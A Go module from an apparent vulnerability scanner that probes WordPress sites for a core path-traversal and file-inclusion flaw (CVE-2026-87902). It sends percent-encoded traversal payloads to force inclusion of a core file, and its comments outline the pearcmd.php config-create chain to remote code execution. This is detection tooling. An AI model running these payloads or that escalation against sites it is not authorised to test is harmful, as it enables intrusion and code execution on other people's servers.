// Package wppagetemplate tests for CVE-2026-87902: an unauthenticated
// path-traversal in WordPress core's page-template resolution
// (get_page_template()), affecting WordPress <=7.1.1, <=7.0.5, <=6.9.8
// and <=6.8.9 (fixed in 7.1.2/7.0.6/6.9.9/6.8.10; CVSS 9.2; GitHub
// advisory GHSA-7hp8-65ch-5whp). Actively exploited in the wild within
// hours of disclosure (2026-09-22).
//
// Root cause: WordPress's own "pagename" slug sanitizer strips LITERAL
// "../" and truncates at literal "/", but leaves percent-encoded
// octets ("%2e%2e%2f") untouched -- get_page_template() then decodes
// those octets before using the result to build an include() path,
// so a value that survives the sanitizer as encoded traversal reaches
// the filesystem as real "../" once decoded. Exploitable only when the
// active theme has a top-level directory whose name starts with
// "page-" (WordPress's own convention for organizing custom page
// templates in a subdirectory -- the advisory names Twenty Twelve,
// Twenty Fourteen, Neve, Hestia and Sydney as themes that ship one,
// "page-templates" being the common directory name across them) --
// the payload has to continue a real directory under that prefix
// before it can climb out of the theme tree at all. A request also
// needs a valid "page_id" (WordPress 404s before template resolution
// without one).
//
// In the wild this is chained into RCE by using the SAME LFI to
// include pearcmd.php (PHP's bundled PEAR CLI, present on many hosts/
// Docker images, especially with register_argc_argv=On) and abusing
// its "config-create" command -- exposed as $argv via the query
// string -- to write a second, attacker-controlled .php file to a
// writable temp directory, then re-triggering the same LFI to include
// and run it.
//
// This package proves only the LFI/path-traversal PRIMITIVE, never
// the RCE escalation: it forces the same include mechanism to pull in
// a harmless, ALREADY-PRESENT WordPress core file (wp-links-opml.php,
// which stays present and unauthenticated-readable on every WordPress
// install) instead of pearcmd.php, and checks the response for that
// file's own distinctive OPML XML root element -- unmistakable,
// entirely absent from the request itself (so there is no reflection-
// false-positive risk the way a match term drawn from the payload
// would carry), and not producible any other way on an unpatched
// install. No file is ever written to the target, the same policy
// this project already applies to EnableFileUploadTest/uploadtest --
// see the HtoH-E exploit guide (internal/api/exploitguide.go) for the
// manual pearcmd escalation steps once this primitive is confirmed.
//
// Every comparison is differential against a FRESH baseline (same
// theme-directory prefix and traversal depth, a target filename that
// cannot possibly exist) fetched immediately before the real payload,
// not a bare "response contains X" check -- the same discipline this
// project's other content-based confirmations already apply.
//
// Deliberately not attempted: guessing which "page-" prefixed
// directory a given theme actually ships. Only the advisory's own
// named example ("page-templates") and the literal shape observed in
// public exploitation telemetry ("templates", i.e. get_page_template()
// appears to already prepend "page-" internally before matching) are
// tried. A non-match does not prove a site is safe -- it only means
// neither of those two specific directory names exist on this theme --
// but a match is real, unambiguous proof.
package wppagetemplate

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityCritical = "critical"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// candidatePrefixes are the pagename value's leading path segment(s)
// tried before the traversal chain -- see the package doc comment for
// why only these two specific shapes are tried rather than a guessed
// wordlist.
var candidatePrefixes = []string{"page-templates", "templates"}

// traversalLevels is deliberately deeper than any real WordPress
// install nests its theme directory under -- a traversal that
// overshoots the filesystem root is a no-op on Linux ("/../" resolves
// to "/"), so there is no need to guess the real depth, the same
// reasoning lfirce's own fixed-depth traversal payload already uses.
const traversalLevels = 14

// opmlMarker is wp-links-opml.php's own, unmistakable root element --
// absent from every payload/baseline URL this package sends, so its
// appearance in a response can only come from that file's real output
// actually executing.
const opmlMarker = "<opml version"

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: 15 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport)}
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (body string, rawReq string, status int, err error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return "", "", 0, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return "", rawReq, 0, err
	}
	defer resp.Body.Close()
	buf, err := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
	if err != nil {
		return "", rawReq, resp.StatusCode, err
	}
	return string(buf), rawReq, resp.StatusCode, nil
}

// discoverPageID finds a real, published page ID via WordPress's own
// unauthenticated REST API (enabled by default) -- get_page_template()
// requires a valid page_id or WordPress 404s before template
// resolution ever runs. Falls back to "2" (WordPress's classic default
// "Sample Page" ID) only when the REST API is disabled/empty -- a
// low-confidence guess that costs nothing extra to try: if wrong,
// every payload below simply 404s and confirms nothing, the same
// honest non-detection as any other precondition this package can't
// verify in advance.
func discoverPageID(ctx context.Context, client *http.Client, root string) string {
	restURL := root + "/wp-json/wp/v2/pages?per_page=1&status=publish&_fields=id"
	body, _, status, err := fetch(ctx, client, restURL)
	if err == nil && status == http.StatusOK {
		var pages []struct {
			ID int `json:"id"`
		}
		if json.Unmarshal([]byte(body), &pages) == nil && len(pages) > 0 && pages[0].ID > 0 {
			return strconv.Itoa(pages[0].ID)
		}
	}
	return "2"
}

// Test probes baseURL for CVE-2026-87902. onAttempt, if non-nil, is
// called with a human-readable line before each real HTTP request.
func Test(ctx context.Context, client *http.Client, baseURL string, onAttempt func(string)) (Finding, bool) {
	if client == nil {
		client = newClient(ctx)
	}
	root := strings.TrimRight(baseURL, "/")
	pageID := discoverPageID(ctx, client, root)

	for _, prefix := range candidatePrefixes {
		if ctx.Err() != nil {
			return Finding{}, false
		}
		if f, ok := testPrefix(ctx, client, root, pageID, prefix, onAttempt); ok {
			return f, true
		}
	}
	return Finding{}, false
}

func testPrefix(ctx context.Context, client *http.Client, root, pageID, prefix string, onAttempt func(string)) (Finding, bool) {
	traversal := strings.Repeat("%2e%2e%2f", traversalLevels)

	baselineURL := root + "/?page_id=" + pageID + "&pagename=" + prefix + "%2f" + traversal + "bbtool-nonexistent-check"
	if onAttempt != nil {
		onAttempt("wppagetemplate: checking baseline for theme-directory prefix \"" + prefix + "\" at " + baselineURL)
	}
	baselineBody, _, _, err := fetch(ctx, client, baselineURL)
	if err != nil {
		return Finding{}, false
	}
	if strings.Contains(strings.ToLower(baselineBody), opmlMarker) {
		// The baseline itself (a filename that cannot exist) already
		// shows OPML content -- not a clean signal to compare against,
		// skip this prefix entirely rather than risk a false positive.
		return Finding{}, false
	}

	payloadURL := root + "/?page_id=" + pageID + "&pagename=" + prefix + "%2f" + traversal + "wp-links-opml"
	if onAttempt != nil {
		onAttempt("wppagetemplate: trying CVE-2026-87902 path-traversal LFI via pagename=" + prefix + "/.../wp-links-opml at " + payloadURL)
	}
	payloadBody, rawReq, status, err := fetch(ctx, client, payloadURL)
	if err != nil {
		return Finding{}, false
	}
	if status != http.StatusOK || !strings.Contains(strings.ToLower(payloadBody), opmlMarker) {
		return Finding{}, false
	}

	return Finding{
		Title:    "WordPress Core Path Traversal / Local File Inclusion in Page Template Resolution (CVE-2026-87902)",
		Severity: SeverityCritical,
		Description: "A request whose 'pagename' parameter starts with the theme directory '" + prefix + "' followed by a " +
			"percent-encoded traversal sequence (which survives WordPress's own pagename sanitizer, unlike a literal '../') " +
			"made get_page_template() include wp-links-opml.php -- a real WordPress core file OUTSIDE the active theme -- and " +
			"its own distinctive OPML XML output appeared in the response. A fresh baseline request (identical prefix and " +
			"traversal depth, a target filename that cannot exist) returned no such content, ruling out a coincidental match. " +
			"This is CVE-2026-87902 (WordPress core <=7.1.1/7.0.5/6.9.8/6.8.9, CVSS 9.2), under active exploitation in the " +
			"wild since disclosure: the identical traversal is being used to include pearcmd.php and abuse its config-create " +
			"command to write an attacker-controlled PHP file to /tmp or /var/tmp, achieving remote code execution -- this " +
			"check proves the traversal/inclusion primitive only and deliberately never attempts that file-write step. " +
			"Upgrade WordPress core to >=7.1.2 (or the matching 7.0.6/6.9.9/6.8.10 point release) immediately.",
		Evidence:   "Response to " + payloadURL + " contained wp-links-opml.php's own OPML XML output; the identical request against a nonexistent filename did not.",
		URL:        payloadURL,
		Exploited:  true,
		RawRequest: rawReq,
	}, true
}
